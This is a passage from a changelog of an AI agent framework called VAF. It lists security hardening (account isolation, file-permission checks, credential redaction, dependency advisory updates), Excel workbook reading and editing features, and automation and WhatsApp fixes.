- The local model server ends with the program that started it also after a chat had to connect to it
  again, or when loading the model was interrupted and repeated. It went on running and kept its
  memory.
- The terminal app no longer ends with an error report when a text reaches the input box just as it
  closes, such as something you said into the microphone.
- On Windows a part of `PYTHONPATH` that is a single blank no longer leaves an entry for the folder
  VAF was started in on Python's module path.
- On Windows the reason an MCP server did not start names a program such as `python3.12` whole, not
  as `python3`.
- On Windows a path such as `.\C:\file.txt` means the same file for the agent in a project folder as
  it does for one started there.
- On Windows a change to an automation is no longer lost when another part of VAF saves the same
  automation at that moment. An approved proposal counted as approved and changed nothing, the
  automation could miss its next start until VAF looked at it again, and deleting it could fail or
  leave a copy in the trash.
- On Windows VAF no longer loses stored data when it reads a file at the moment another part of it
  saves that file. The settings could fall back to their defaults, which the next save kept, and
  notifications, reminders, paired devices, tool permissions or a saved question could be gone. A
  file that another program keeps in use is no longer written over; try the change again then.
- On Windows, Linux and macOS a stored file that VAF may not read, such as one that belongs to
  another account after a start with `sudo`, is no longer replaced by an empty one. The change is
  refused until the file can be read, and Settings says that it was not saved; before, the page
  lost its connection there. Importing a skill again keeps the installed one then. The same holds for VAF's certificate authorities: they are
  kept, where VAF made new ones that every device had to install and every Veyllo App had to pair
  with again. If VAF needs the authority for a new certificate, other devices cannot reach it until
  then; the log and Settings, Local Network name the file and what to do.
- `vaf users reset-password` failed after you typed the new password; it now sets it. If
  the account's record changes while you type, the command changes nothing and asks you to
  run it again. Stopping at the new password or at "Reset it anyway?" (no, Ctrl+C or the end
  of input) says "Cancelled." and exits with code 0, and after three failed attempts it says
  that no password was set.
- `vaf setup` stops at the first Ctrl+C at any of its questions, the agent name and the API
  key included, and creates no account.

### Security

- The WhatsApp library is updated to 7.3.1, which contains the vendor's current security fixes. Do
  not share older `whatsapp_qr_<date>.log` files: they can contain private data. Delete them if you
  no longer need them.
- A connection of the web interface belongs to its account until it has ended, and nothing is
  carried out for it once it is being closed: after a sign-out, when an account is deactivated
  or when the line breaks. This matters for a VAF with more than one account. Restart a running
  VAF.
- The steps of a run in the background are shown to no other account. A tool's name, input and
  result, and the note that a conversation was shortened, go only to the chat or room they belong
  to; a run without one, such as an automation, shows them on no VAF page. The note that a draft
  waits goes to its chat or room, else to the pages of its account. Restart a running VAF.
- Error messages and logs of the memory and account database, the `memory_db_echo` log
  included, no longer show the parameters of a query; a failed password reset could print the
  new password's hash.
- Every tool that searches, lists, copies or sends a folder now judges each file in it by the same
  rule as a direct read of that file, and never follows a link to a place the account may not
  read. This holds for the code search, the linter, the file and folder listings, the librarian,
  the copies into a sandbox and into the browser, the folder uploads over SSH and FTP, the
  workspace window, and what the coding agent reads of a project before it plans. The answers say
  how many entries were left out; what that changes for uploads and test runs is under "Breaking
  changes". For applications built on VAF: `vaf.walk_allowed` is this walk for a tool of your own,
  and `copy_in(..., walk=)` of a sandbox environment takes it. Restart a running VAF.
- VAF only shows the folder of a finished project or document in the file manager and never starts
  what is in it. On a Mac the Finder now opens with the folder selected.
- The linter of the coding agent starts nothing that a project brings along and downloads nothing.
  It checks Python with ruff, the syntax of JavaScript with Node.js and Java with javac, on a copy
  of the files and without VAF's environment. Of a project's ruff settings it uses the rules and
  how they judge, not a file they extend, and it says so. ESLint and the TypeScript compiler run
  in the sandbox, where the agent starts them with `run_tests`.
- The agent does not write into the folder of your own web interface while it is set
  (`vaf server ui set`), as it never writes into VAF's own folder: its pages run with the sign-in
  of whoever opens them. This holds for the file tools, the coder, git and notes tools, the
  sandbox environments and the output file of an automation, for every account. An environment
  made for that folder earlier is stopped. The refusal says what to do: let the agent work in a
  copy, or run `vaf server ui reset` before it changes the folder. Reading stays allowed, and
  your own editor and terminal are not affected. `vaf.is_vaf_state` answers for the folder too,
  so a tool of your own that asks it needs no change.
- For developers of the web interface: its development server (`npm run dev` in `web/`) now listens
  on 127.0.0.1 only. An installation that only runs VAF never starts it. The agent is told not to
  start a server of that kind for the whole network either.
- A letter you were typing when a confirmation opened in the terminal app could answer it. A key
  now counts only once the question has been on the screen for about a second without one; until
  then the row with the keys is dim.
- The project context of a chat, an automation and a thinking run comes only from a `VAF.md` the
  account it works for may read, also when the project is the shared folder of an agent room or
  the folder the VAF service runs in. For applications built on VAF this holds for an agent with
  a `user_scope`.
- VAF reads a project's `VAF.md` (or `.vaf/VAF.md`) only when the file really belongs to the
  project.
- VAF hands a sub-agent or a background workflow its task privately instead of on the command
  line, so nobody else on the machine can read it there, and a task with several lines or
  special characters arrives complete on Windows. The folder it works in may have any
  characters in its name. A sub-agent's window on Windows shows its title a moment after it
  opens, and on macOS its first line is a short start command. Restart a running VAF.
- VAF no longer reads or changes `.vaf/main` of the folder it is started in, so a goal, plan or
  note that a downloaded folder brings along there has no effect. A chat has the same working
  memory wherever you open it. The service deletes the working memory of a chat after 48 idle
  hours, now also for chats you use in a terminal, in any folder. The chat itself stays.
- An automation reads and writes only the working memory of its own account. An application's
  agents without a stored chat have one per `user_scope`.
- VAF keeps no intermediate files of a research in the folder it is started in. The sections
  stay in memory until the report is written, so a research that was interrupted starts from the
  beginning when you ask again, and research also works in a folder VAF cannot write to. Files
  left in `.vaf/tmp/research_checkpoints` are not used and can be deleted. Restart a running
  VAF.
- The folder VAF is started in has no say in which containers run: VAF's services are started,
  stopped and removed from its own installation alone.
- What VAF's own launchers and processes start no longer loads Python modules from the current
  folder, and an entry of `PYTHONPATH` that is not an absolute path is not passed on. Restart a
  running VAF.
- VAF looks up the programs it starts, such as git and Docker, only in the absolute folders of
  `PATH`, no longer in the current folder. This also holds for the commands the agent runs: on
  every system they get a `PATH` without its empty and relative entries (with `~` written out on
  Linux and macOS). Restart a running VAF.
- An MCP server's command, address and error text are sent to administrators only. Any other
  account gets the server's name and state, and the host of a server it can sign in to. When a
  call fails, the agent's answer names the server, not its address.
- `undo` and `vaf snapshot` treat a folder's stored snapshots as untrusted. In a folder that
  came from somebody else, such as a cloned repository, `undo` could overwrite files outside
  it or its git configuration, and `vaf snapshot clean` could delete other folders. In a
  folder without git, links are left alone and named now, and are no longer part of a
  snapshot, and `undo` says how many files it wrote and why it left one alone. In a git
  project it says which commit git went back to and no longer replaces the project notes and
  the list of snapshots with older ones; git replaces a link where it restores a file, and
  writes nothing through it. `undo` also no longer replaces a project's own top-level
  `metadata.json`, a project below a folder named like `my.github.io` is saved,
  `vaf snapshot clean --keep 0` removes all snapshots, and the home folder keeps none. A git
  setting `diff.orderFile` whose file cannot be read no longer stops VAF's snapshots, history
  and diffs in a project.
- A signed-in account that sent its first message into a new chat with a document, a
  selection, the browser or an image open, opened a document into a new chat, or got a first
  Telegram message from the agent, could be locked out of that chat: while the message waited,
  and for good if VAF restarted meanwhile. Such chats now belong to that account from the start.
- Status lines in the web chat (router, context, the runner's steps) now reach only the
  chat and account they belong to. A newly opened connection receives no past status
  lines, and a credential typed into a message is hidden in them.
- A Telegram message that fails to go out because of a network error no longer puts your bot
  token into the agent's answer or into VAF's logs. The same holds for a voice note or a file
  VAF could not download from Telegram.
- **VAF's sanitizer runs on DOMPurify 3.5.1, the WhatsApp bridge on ws 8.23.4 and
  protobufjs 7.6.6.** DOMPurify up to 3.4.17 has two advisories in its `SAFE_FOR_TEMPLATES`
  mode, ws up to 8.22.2 lets a server exhaust memory with pings, and protobufjs up to 7.6.5
  can recurse without bound in `Any` conversion and decode malformed input across field
  boundaries. The DOMPurify, ws and `Any` advisories could not be reached: the sanitizer never
  uses that mode, the bridge's only socket goes to WhatsApp's own server, and WhatsApp's
  messages contain no `Any` field. Only the low-severity decoding fix touches data VAF
  receives, the messages that arrive from WhatsApp. Lint tooling gets minimatch 11.0.13 and
  semver 6.3.2 and 7.8.6 (a denial of service through crafted patterns and version ranges).
  `vaf update` installs the web packages and rebuilds the interface at the next start; the
  bridge installs its new packages by itself at its next start. Nothing changes in what you
  see or in how WhatsApp behaves.
- **The web build uses postcss-selector-parser 6.1.6, and the WhatsApp bridge no longer contains
  axios.** postcss-selector-parser up to 6.1.5 needs a long time for a crafted stylesheet
  selector; VAF parses only its own stylesheets with it, while it builds the interface. The new
  WhatsApp library does without axios.
- **On a Mac the protection of folders also recognises them under their other names,** in the file
  tools, for project folders and in the check of commands that delete folders. Blocked file names
  are recognised in any letter case on macOS and Windows.
- **Passwords and keys passed to a tool are hidden as `[redacted]` in more cases,** in the
  confirmation, the tool card and the logs, also when code in the sandbox or an application of
  your own makes the call. The error for a call VAF could not run no longer repeats them.
  Everything else the tool receives is shown in the confirmation, long values shortened. In
  plain text such as a command line, the word that follows a name like `password` is hidden, and
  the rest of the line stays. This holds inside quotes too: a command inside a value or behind it
  is readable before you allow it. That one word is hidden whatever it is, so a program or a path
  directly behind such a name is hidden as well. A password of several words in quotes is hidden
  whole for `curl`, `wget`, `mysql` and similar programs at the start of the command; elsewhere,
  and where the program could take it for a command, its first word is, in the confirmation and in
  the event that carries it.
- **A password you gave the agent stays out of the terminal's word suggestions.** Once the agent
  has stored it, it is gone from the suggestions of every open terminal and from the saved list,
  whether the terminal runs the agent itself or is connected to the running VAF. The input history
  file of the terminal loses it as well when the running VAF stored it. Two windows no longer
  overwrite each other's learned words. An earlier line that is only one word is no longer
  suggested. If you gave the agent a password in a chat with an earlier version, you can delete the
  files `~/.vaf/history` and `~/.vaf/autosuggest.json`: VAF makes both again, and you lose only the
  earlier lines behind the arrow keys and the learned words. A backup made before may
  still hold them.

## [0.1.0a38] - 2026-12-03

### Added

- **Excel workbooks as a framework primitive**: `vaf.read_workbook(path, locale=...)`
  returns a workbook's sheets with values, formulas, the text Excel shows (number formats
  such as `1,798.25 €`, dates, percentages), fonts, fills, borders, column widths, merged
  cells and frozen panes; `vaf.open_workbook(path, mode=...)` opens one for reading,
  streaming or editing, and keeps the macros of an `.xlsm`. Numbers and dates are shown in
  the language you pass as `locale=` (`1.798,25 €` in German) for VAF's seven interface
  languages, and in English without it; a locale named in the format itself wins. A
  workbook that cannot be opened says why with a stable `reason` code.
- **Workbook reads can calculate formulas**: `vaf.read_workbook` and `vaf.workbook_text`
  take `calculate="on"`: formulas without a saved value are calculated for the read when
  LibreOffice is available and `workbook_recalc` is not `off`, kept in memory per file
  revision and account, never written to the file. `calculate="cached"` uses such a
  calculation without starting one. `WorkbookModel.calculation` (in the text, a line of
  it) says what happened or why not: `calculated`, `pending`, `failed`, `unavailable` or
  `off`, with a reason code; in every state but `calculated` the file's own values stay.
- **Excel viewer**: workbooks open in an Excel-like viewer next to the chat, with fills,
  bold and italic text, number formats such as `1,798.25 €` (in your interface language:
  `1.798,25 €` in German), column widths, merged cells, frozen header rows, row and column
  headers, sheet tabs, a formula bar, full screen and a download button. A workbook the
  agent creates opens there from its green chat chip (the arrow beside it still downloads
  it at once) and reloads when the agent changes it; a workbook you attach or open from the
  workspace shows the same table instead of a PDF preview, with **Add to chat** for the
  selected cell; a macro workbook (`.xlsm`) can be attached as well. Large sheets are shown
  250 rows at a time, with the frozen header rows kept on top.
- **The agent edits Excel workbooks**: it creates or changes workbooks with values and
  formulas, bold, colours, number formats, borders, merged cells, column widths, frozen
  rows, new and renamed sheets, and inserted rows with every reference moved as Excel moves
  it, and it shows the rows it changed. The result lands in the chat as a file you open in
  the spreadsheet viewer and download from any device. A workbook from elsewhere is never
  changed; the agent edits a copy in the chat, named `<name> (bearbeitet).xlsx`. Formulas
  that would fetch from the internet or run a program when the file is opened are refused.
- **Excel workbook editing as a framework primitive**: `vaf.edit_workbook(path, operations)`
  applies a list of operations (values and formulas, formats, new and renamed sheets,
  inserted rows with every reference moved) to one load of a workbook and saves it once,
  all or nothing, in the capped workbook worker, and returns the saved bytes with a
  `vaf.WorkbookEdit` report (changes, what the save could not keep, a readback of the
  changed rows). A failed operation raises `vaf.WorkbookOperationError` and nothing is
  saved.
- **Workbooks the agent edits show their numbers**: after every edit VAF recalculates the
  formulas, so totals appear in the viewer and in the downloaded file on any device, and
  the agent is told which cells show an error such as `#REF!`, `#DIV/0!` or `#NAME?` and
  where it starts. VAF uses the LibreOffice that comes with its Docker services, or one
  installed on your computer, and hands it only a copy of the cells rebuilt by VAF, never
  the file itself: no macros, links, charts, pictures or comments reach it. With neither,
  the workbook still saves, but its formulas stay empty until it is opened in Excel or
  LibreOffice, and the agent is told why. A workbook too large or too slow to calculate
  here still saves, with its formulas left for Excel; that includes very large workbooks
  of structured table references and, when VAF uses the LibreOffice installed on your
  computer (not the one in Docker) on Windows or where no private temporary folder is
  available, any workbook with a formula or a defined name's definition that contains the
  letters "cell" or "info" (a reference to a sheet named Info counts). The
  admin setting `workbook_recalc` chooses `auto`, `container`, `host` or `off`.
- **`vaf.WorkbookOperationError` says why, for a caller that words it itself**: `.code` (one of
  `vaf.WorkbookOperationError.CODES`, such as `refused_function`, `formula_invalid` or
  `text_too_long`), `.cell` and `.name` (the refused function) beside the English text.
- **`vaf.recalculate_workbook(path)`, `vaf.WorkbookRecalc` and `vaf.RECALC_REASON_CODES`**:
  values for the formulas without one that LibreOffice can calculate here, for a workbook
  saved another way, written into the file's own bytes with everything else kept;
  `vaf.edit_workbook` does the same after its save (`recalculate=True`) and reports it in
  `WorkbookEdit.recalc`, with the formulas that show an error and their cells, and a stable
  reason code when the pass could not run or finish; the report's counts and cells say which
  formulas a finished pass left empty.
- **Edit Excel workbooks in the grid**: open a workbook from its chat chip and choose Edit, or
  let the agent open it, then type into the cells as in Excel, with the formula bar, Enter,
  Tab, the arrow keys, undo and redo, and Alt+Enter for a line break. Saving keeps every
  format, formula, merged cell and sheet name of the file and calculates the formulas again,
  and says which formulas show an error, or why they were not calculated and what to do about
  it. A cell that cannot be saved (a formula that would fetch from the internet, for example)
  is named, with what to change, in your language. Numbers and dates are typed in your language
  (`1.798,25` and `1.3.2026` in German). If the file changed in the meantime, your cell
  changes are kept and you choose what happens. A save that would lose shapes or slicers goes
  to a copy beside the file. An attached workbook can be edited the same way: its first save
  creates a copy in the chat that you can download, and the attachment stays as it was.
- **A Word preview without the document service is safer**: when the document service is
  down, a DOCX preview converts with a contained LibreOffice that never uses your own
  LibreOffice settings and is ended, with every process it started, when the preview is
  done; a document too large or too slow for it shows in the simpler layout instead.

### Changed

- **Workbooks use the whole Document Viewer**: an attached workbook fills the panel's width
  and height and follows a resize, like a spreadsheet program, instead of a page-wide box,
  and the grid draws empty rows and columns up to the panel's edges.
- **The agent reads Excel workbooks as Excel shows them**: `read_file`, the librarian and
  every chat upload now show every visible sheet (up to 20 at once, not the first three;
  hidden and further sheets are listed and read by name with `sheet`), show numbers, dates
  and percentages with their formats (`1,798.25 €`, not `1798.25`), show each formula next
  to its value, and page through large sheets with `sheet` and `start_line` instead of
  stopping at 50 rows. A workbook of more than 500,000 cells is still read, its values
  without their formats and its formulas not shown. `.xlsm` files are read as workbooks,
  also when sent through Telegram or Discord. Embedders get the same text from
  `vaf.workbook_text`.
- **Excel files need openpyxl 3.1.3 or a later 3.1 release**: VAF now checks every part of
  a workbook before opening it, the way openpyxl 3.1.3 and newer read it; with 3.1.2 or
  older that check fails for some workbooks. A source install asks for
  `openpyxl>=3.1.3,<3.2` and `vaf update` installs it; the pip package's `docs` extra asks
  for the same range (`pip install --pre 'vaf[docs]'`).

### Fixed

- **The local engine and Piper install on Debian 12, Raspberry Pi OS and a Mac with
  python.org's Python 3.10**: their Python (3.11.2, or 3.10.11) cannot unpack those
  archives safely, so the install always failed there. The installer now sets up
  Python 3.12 for VAF on such a machine, and an existing install says to run the
  installer again.
- **Less memory when opening a Word or PowerPoint file**: opening or reading one set aside
  memory for the largest allowed file (100 MB) before reading it. It now takes only what
  the file holds. This matters most on Windows, which counts memory set aside against VAF
  even when it is never used.
- **Excel amounts calculated by a formula show in the viewer and to the agent**: a
  workbook saved by a program that does not calculate (a script, another tool) showed its
  formula cells empty. VAF now calculates them with LibreOffice when the workbook is opened
  or read, without changing the file, and says that the values are calculated by VAF; when
  it cannot calculate here, it says why.
- Saving a workbook from the document editor no longer rebuilds it from a plain table, which
  dropped its formatting, formulas and sheet names.
- When the agent opens a document while the code viewer holds text you have not saved, the
  code viewer stays open in front of it instead of closing and losing that text.
- Reading an Excel file in the file reader, the librarian and the document view now checks
  every part of the workbook before opening it. One that holds more than these readers can
  open with bounded memory (more than 128 MB unpacked, 2,000,000 cells, 1,000,000
  different texts, 100,000 styles and names, and the other limits listed under "too large
  to open here" in the document reading guide) is answered with "too large to open here";
  one with content Excel never writes (a document type, another text encoding, a row past
  16,384 cells) with "not a valid Excel file". No entity in the file is expanded. An old
  `.xls` file now says to save it as `.xlsx`, and a password-protected workbook says that
  it is one.
- Excel files are now opened by a separate program with a memory limit (1 GB by default)
  and a time limit (60 s by default). A file that would need more is refused, and VAF keeps
  running. An administrator can change both limits (`workbook_worker_memory_mb`,
  `workbook_worker_timeout_s`), or switch the separate program off by setting
  `workbook_workers` to 0, which opens Excel files inside VAF again without these limits.
  Several Excel files can be opened at the same time, as many as the free memory allows.
  Opening an Excel file takes about a fifth of a second longer, and longer for a large one;
  the document view opens it twice and so waits twice as long. The limits cover reading in
  the separate program. A program built on VAF that asks for a whole workbook, to read or to
  edit it, gets it loaded once more inside VAF, without these limits; VAF's own document
  view and file reading never do this. On macOS the memory limit is checked every few
  milliseconds instead of being enforced by the system.
- When Excel files cannot be read for a moment, the document view says so. If saving fails,
  a notice "Your changes were not saved" with Save again appears above your changes, which
  stay on screen; nothing is written and no copy is made. If the file could not be reloaded
  while you have unsaved changes, the button reads "Back to my changes".
- The document editor no longer misses a change the agent makes after you pressed Bold or
  a font size with nothing selected (the change now shows, and a later save sends what you
  see), and saving an HTML file no longer keeps the colour marking of passages you marked
  for the agent.
- After converting a ZIP install into a git checkout, `vaf update` now reinstalls the web
  interface's packages. It used to keep the packages the ZIP came with whenever
  `web/node_modules` existed, and still reported a successful update.
- On Linux and macOS, a backup's report no longer lists VAF's own `config.json.lock` and
  `inference_profile.lock` as "not one of VAF's stores". These two empty files can stay in
  the VAF folder after VAF changes its settings; they are now known, never backed up, and a
  restore leaves them in place.
- **The agent no longer saves text as an Excel file**: asked for a workbook, `write_file`
  could write CSV text under an `.xlsx` name, a file Excel cannot open, and report it
  written. `write_file` now refuses text for an `.xlsx` or `.xlsm` file (a workbook's own
  bytes can still be written with `content_base64`), `document_writer` refuses such a
  file, and both send the agent to `edit_spreadsheet`.

### Security

- **The web interface's development tools use cross-spawn 7.1.2.** Version 7.0.6, which
  the code checker ESLint pulls in, could let a crafted argument break out of its quotes on
  Windows when it started a batch file through `cmd.exe` (GHSA-ghv9-86vm-4v8m, rated
  critical). The built web interface does not contain the package, so a running VAF web
  interface was not exposed, and the pip package never contained it. If you installed VAF
  from source, `vaf update` replaces the old copy in `web/node_modules`; otherwise there is
  nothing to do. The coding agent's lint tool fetches its own ESLint on use and is not
  affected by this change.

## [0.1.0a37] - 2026-11-23

### Added

- **`vaf.describe_error(exc)`**: the text of an error that is safe to send back. An
  operating-system error gives only the operating system's words for it, never the absolute
  path it quotes; what was withheld goes to the log.
- **`vaf.is_overlong_path(path)`**: True for a path longer than any file system opens (4096
  characters). Ask it first, before `vaf.is_remote_path`, for a path that comes from outside.
  `vaf.contained_path`, `vaf.safe_entry_name` and `vaf.jail_allows` already apply the limit
  themselves.
- **`vaf.RoomTriggerWatch.rewind(task_id, cursor=None)` and `hit.since`**: when a hit's
  `newest` cannot be persisted, hand `hit.since` back with `rewind` and the next tick reports
  the same frames again, instead of moving past them. The watch also keeps each position
  bound to the room it counts in and to the task's `incarnation`, so a trigger moved to another
  room, or a task created anew under an id, is set again as on first sight: at its persisted
  `trigger["cursor"]` when it carries a positive one, otherwise at the room's newest frame.
- **`vaf.strip_think_blocks(text, greedy=False)`**: the rule VAF uses to remove a model's
  marked reasoning (`<think>`, `<thinking>`, `<redacted_reasoning>`), for applications that
  store or forward a stream.
- **`vaf.ResourceQueue` and `vaf.resource_queue` take `one_key_at_a_time=True`.** The slots
  are then shared only by callers of one key, and a caller of another key waits until they
  have left, without being overtaken. For a resource that keeps state per person. On such a
  queue, `slot(key, group=...)` narrows it further: callers of one key share the slots only
  when they name the same group, and a fresh `object()` as the group runs alone.
- **`vaf.returned_turn_copy(answer, turn, clean=None)`** for applications that store what
  `run()` returned: it takes off VAF's own status tag at the start and marks a handled
  failure, so the stored answer reads like the streamed one.
- **Veyllo App: tools kept off messaging channels, behind a card on your device.** The host
  shell, host Python, SSH, FTP, the sandbox environments, the browser agent, background
  commands, timers and the tool and workflow builders can now be used through the Veyllo App.
  Each call first shows a card on your device with the tool and everything it will run, and
  runs only after you tap Yes, once; a first connection to a server shows that question on the
  card too, and tabs, carriage returns, long runs of spaces and unusual space characters are
  marked, so nothing in the call can hide off-screen or pass for something else. After a No,
  VAF asks nothing more in that reply. This holds for your messages in the app, for a line to
  your VAF agent (`@` and its name) in the Veyllo App room, which shows that a card is waiting,
  and for requests of the app's own agent. Telegram, WhatsApp, Discord and mail stay as they
  were, and a timer or a background command that ends keeps the old rules. Needs a Veyllo App
  version that shows these cards; with an older one the reply says the tool was not run.
- **Veyllo App room.** As soon as you pair a Veyllo App, a chat with the Veyllo App symbol
  appears at the top of the chat list and stays there. It shows everything you, your VAF agent
  and the agent in your Veyllo App wrote to each other. What you write there goes to the agent
  in your Veyllo App; start a line with `@` and the first word of your agent's name to ask your
  VAF agent instead. Your VAF agent reads along but answers only when you name it, when you
  write to it from the app, or when the app's agent asks it, so the two agents never both
  answer the same line. A line to the app shows whether it was delivered, and why not. Writing
  to the agent in the Veyllo App needs a Veyllo App version that supports it, which today's
  store version does not yet; until then the room says so and `@` still reaches your VAF agent.
  In the terminal, `vaf devices say "..."` writes into the room and the session panel shows
  it. Its message box is the chat's own, with the same look, size and microphone; attachments
  and calls are switched off there, and the hint reads "Ask the Veyllo App…".

- **DeepSeek reads images.** With `deepseek-flash` as the model, VAF now sends images to
  DeepSeek itself instead of needing a separate vision provider. `deepseek-v4-pro` and
  `deepseek-auto` still cannot read images; choose a vision provider for them as before.
- **The agent learns of an AI provider refusal it can fix.** When the provider refuses a
  reply because of a malformed tool call or its content check, the agent is now told once,
  without the provider's raw message, and tries again. Rate limits, login and server errors
  are never sent back to the model.
- **FTP reads part of a file and shows its size and date, and the server can come from your
  stored credentials.** The `ftp` tool reads a slice of a file on the server (the end of a big
  log, without downloading it) and shows a file's size and modification time. When you stored
  the host, login or port as credentials, your agent writes `ftp://$FTP_USER@$FTP_HOST:$FTP_PORT`
  and VAF fills them in; the first connection still asks you and shows the server.
- **Veyllo App: files reach the app later too.** A file your agent sends while the Veyllo App
  is not connected now arrives with its message when the app connects again (up to 10 files
  per account, 25 MiB each, kept for 7 days); before, only its name arrived.
- **Unpair from the app.** Removing VAF in the Veyllo App now also removes the device in VAF.
- **`vaf.own_links_as_labels(text)`** for applications that show VAF's text outside a
  terminal: a coding agent's result or a workflow's answer names its files with a terminal
  link, and this turns only that link into its path.
- **`vaf.RateWindow`**: a per-key sliding window (at most N units per key in any window of
  seconds), for a lane that serves several people. VAF's own Veyllo App limits and the web
  room lane use it.

### Changed

- **Python 3.10 to 3.13 only.** The package now declares `requires-python = ">=3.10,<3.14"`, so
  pip refuses a newer interpreter instead of failing while it builds dependencies, and
  `scripts/setup_mac.sh` builds the venv with the newest supported Python it finds
  (`python3.13` down to `python3.10`, then `python3`) instead of Homebrew's newest. Without
  one it stops and names `brew install python@3.13`; an existing venv on an unsupported Python
  is rebuilt.
- **For applications built on VAF: the account directory also names the account behind a
  scope.** A directory registered with `set_account_directory_resolver` now answers the
  account name for scheduled work and for `user_scope`, which used to get a synthetic
  `scope_` name. A name is used only when it is a file name that means the same folder on
  Linux, Windows and macOS (no trailing dot, no decomposed accents, no invisible
  characters, no device name such as `CON`, no Windows short name such as `ALEXAN~1`, at
  most 255 bytes), is not "admin" or the machine owner's name,
  does not start with `scope_` and belongs to exactly one account (compared without case
  and in one Unicode form); otherwise the scope keeps its synthetic name.
- **The document editor opens Word and PowerPoint files up to 100 MB.** A larger one is
  refused with "too large to open here (over 100 MB)" instead of being read whole into
  memory. The text of a Word or PowerPoint file attached in a chat is read up to 20 MB, as
  before.
- **Speech voices whose licence forbids commercial use are no longer offered.** VAF now
  offers only voices whose licence allows commercial use, and records each licence. Piper on your
  computer speaks English, German, French, Spanish, Italian, Icelandic, Swedish, Ukrainian,
  Kazakh, Greek and Dutch; the other languages are read by the English voice, and VAF says
  so once. English, German and French get another voice (114, 77 and 77 MB). The speech
  container drops Japanese and Turkish, for which no voice with such a licence exists, and
  gets new voices for English, Russian and Chinese. Voices an earlier version downloaded and
  this one no longer offers are deleted; a container voice from an earlier version is
  downloaded again at the first start (28 to 77 MB per language).
- **API, llama.cpp and vLLM in one picker in the terminal app.** `c` and Settings > AI Provider
  list `local · llama.cpp` and `local · vLLM` above the API providers; picking an engine there or
  under Settings > Engine moves the main chat to this machine, and asks before installing vLLM.
  While vLLM runs, the top bar names the vLLM model instead of the llama.cpp file.
- **`vaf models config provider` refuses a provider without an API key** (exit 2), like
  Settings, and `vaf models config subagent_provider` now switches the sub-agent provider on
  instead of storing a name that did nothing. `vaf engine` says when the main chat still runs
  on an API provider.
- **The local model now runs on llama.cpp 1.0.0 (build b12359).** As before, VAF installs
  only the build it ships with, and its checksum is checked before anything is unpacked.
  llama.cpp now lives in its own folder, `bin/llama-cpp/`. Updating it no longer removes an
  installed vLLM environment or Piper voice. The first start after the update downloads the
  new build (about 13 to 36 MB on Linux and macOS, up to about 700 MB on Windows with an
  NVIDIA GPU) and checks that it starts on your computer before anything is replaced; if it
  does not, the old build keeps running and stays installed. Only then is a llama server that
  is still running stopped and the old llama.cpp files in `bin/` removed.
- **Screenshots your agent takes to check its work no longer pile up as attachments.** They
  now show inside the step that took them, and when there are many, as one row you scroll
  sideways. Click a picture to see it large. Files you asked for stay attachments as before.
- **The phishing filter's documentation now lists what it really scores.** Look-alike domains
  were never scored; the dead rule that claimed to is gone.
- **Veyllo App: no more probing an app that is not connected.** When the Veyllo App is not
  connected, your agent asks it at most twice per turn and then tells you to open the app; its
  send tools say the message is kept and whether a push notice goes out. VAF calls the paired
  device the Veyllo App everywhere.
- **CI now tests every push and release against `requirements.lock`**, one hash-pinned lock
  for Linux, macOS and Windows on Python 3.10 to 3.13, so a new upstream release can no longer
  turn a push red that the local checks passed. pip, the tools that build a package from
  source and the release build tools come by hash too. A separate daily run installs the
  newest versions and reports what broke without blocking anything. `scripts/ci_check.sh`
  runs in a venv built from the same lock, one per checkout, and no longer installs anything
  into your `venv/`. Each lane installs the lock into a fresh virtual environment, so packages
  a CI runner's own Python ships (pipx on Windows) are neither tested nor reported as drift.

### Fixed

- **Windows: settings saves no longer fail with "Access is denied".** Turning your own WhatsApp
  off in Connections, or any other settings save, failed when VAF read its configuration at the
  same moment. A WhatsApp message queued by the CLI or a sub-agent is also no longer lost when
  two senders pick up the queue at once.
- **Automations: a run that failed or ran out of time is shown as failed and no longer counts as
  done.** A workflow automation with a failed step, a prompt automation whose model call failed or
  came back empty, and one stopped by its time limit were recorded as successful runs: chat and
  notifications showed them as done, and the automation counted as finished for the day. They now
  show as failed, with the error the run reported (or a note that the model gave no answer, or
  that the time limit was reached and what to change), and say what happens next: a recurring
  automation runs again at its next time, a one-time automation is used up by its run and never
  runs a second time. A one-time automation that has run is not restored from the trash, and
  `vaf automation run` refuses to start it again.
- **Automations: a run that gave several answers delivers all of them, and `vaf automation run`
  keeps its window open after a failed run.** Before, only the last answer arrived, and the
  window closed as if the run had succeeded; it now shows why the run did not finish.
- **Automations: a restored automation is scheduled again right away, and a deleted one stops.** An
  automation brought back from the trash only ran again after VAF restarted or another
  automation was created or changed, and one deleted in the app or by the agent, or deleted or
  switched off in the terminal while the app ran, still ran at its next time, every day, until
  then. A restore now schedules it at once, and an automation runs only while it is still saved
  and switched on. An automation that was due in the same half minute as another automation
  was created, changed or restored no longer moves to its next time without running.
- **Automations: the list no longer waits on an account store that cannot be reached.** The
  account behind each automation (its time zone decides the next run) is now read once per
  listing from the account directory, and a store that could not be reached is not asked again
  for 30 seconds; before, every listing asked it again for every task, about two seconds each
  on Windows, and the app's automations window waited for it. While the store is down a
  tenant's next run shows in server time, as it did before, and goes back to the tenant's own
  time zone once the store answers again.
- **Automations: two changes made at the same moment no longer undo each other.** Changing an
  automation in the app while the agent, an approved proposal, the terminal or a second window
  changed another field of it could put the other field back; a run that ended put back a time
  or switch changed while it ran, and brought back an automation deleted during it. Each change
  is now written onto the automation as it is at that moment, one at a time, and a run that ends
  never marks an automation created again under the same id as done. A room-triggered run starts
  only once the position it read up to is saved, so a restart does not run it twice.
- **WhatsApp no longer sends one message twice after a failed start.** When WhatsApp failed
  while starting, a second sending loop could run next to the first. A message sent from the
  command line or a sub-agent could then reach the contact twice. A failed start now stops
  cleanly and says WhatsApp is not running. WhatsApp then stays off until you press Start or
  restart VAF.
- **Restarting your own WhatsApp connection keeps it running.** The old connection could
  still report an expired session after it was replaced, and that switched the new
  connection off again. Messages from a connection that is being replaced are now ignored.
- **Restart WhatsApp says which accounts it could not start.** When an account's previous
  connection has not ended yet, an admin's restart names that account and says to try again
  in a minute, or to restart VAF if it still fails.
- **WhatsApp: an account that is not an admin can no longer stop or restart WhatsApp for
  everybody.** Starting, restarting and switching WhatsApp off now act on that account's own
  connection, and an expired session stops only the connection it belongs to. While WhatsApp is
  switched on for the server, a newly linked account's connection starts as soon as it is
  switched on, without restarting WhatsApp for everyone. The connection dot, the status in
  Connections and the WhatsApp window show your own account's connection, the window's buttons
  say "Start WhatsApp" and "Restart WhatsApp", and it no longer says the session expired when
  your connection is only switched off or not started. An admin's start, restart and switching
  off still act on everybody's.
- **A local MCP server can no longer freeze its tools.** A call to a local MCP server now gives
